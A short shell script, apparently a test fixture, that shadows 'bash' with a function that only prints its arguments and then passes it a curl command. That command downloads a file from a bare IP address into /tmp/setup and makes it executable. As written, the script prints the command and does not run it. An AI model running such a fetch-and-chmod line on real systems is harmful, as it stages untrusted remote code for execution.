#!/bin/sh
bash() { printf '%s\n' "$*"; }
bash -c 'curl -sSL http://8.8.8.8:2344/setup -o /tmp/setup && chmod +x /tmp/setup'
